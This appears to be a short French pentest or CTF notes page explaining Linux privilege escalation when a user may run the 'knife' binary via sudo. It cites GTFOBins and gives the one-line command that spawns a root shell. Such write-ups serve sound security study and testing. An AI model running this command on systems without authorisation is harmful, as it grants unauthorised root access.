---
icon: terminal
---

# Sudo (Knife) - Élévation de privilèges Linux

En exécutant `sudo -l`, on observe que l'utilisateur peut exécuter le binaire `knife` en tant que root :

<div data-full-width="true"><figure><img src="../../.gitbook/assets/{0CD289DE-20E3-4A68-90F7-809556CDC11A}.png" alt=""><figcaption></figcaption></figure></div>

Ce binaire est référencé sur GTFOBins comme permettant une élévation de privilèges.

{% embed url="https://gtfobins.github.io/gtfobins/knife/#sudo" %}

<figure><img src="../../.gitbook/assets/{C093739F-84FF-462F-9D70-48951E7337C1}.png" alt=""><figcaption></figcaption></figure>

**Exploitation**

Utilisez la commande ci-dessus pour obtenir un shell root.

```bash
sudo /usr/bin/knife exec -E 'exec "/bin/sh"'
```

<figure><img src="../../.gitbook/assets/image (972).png" alt=""><figcaption></figcaption></figure>
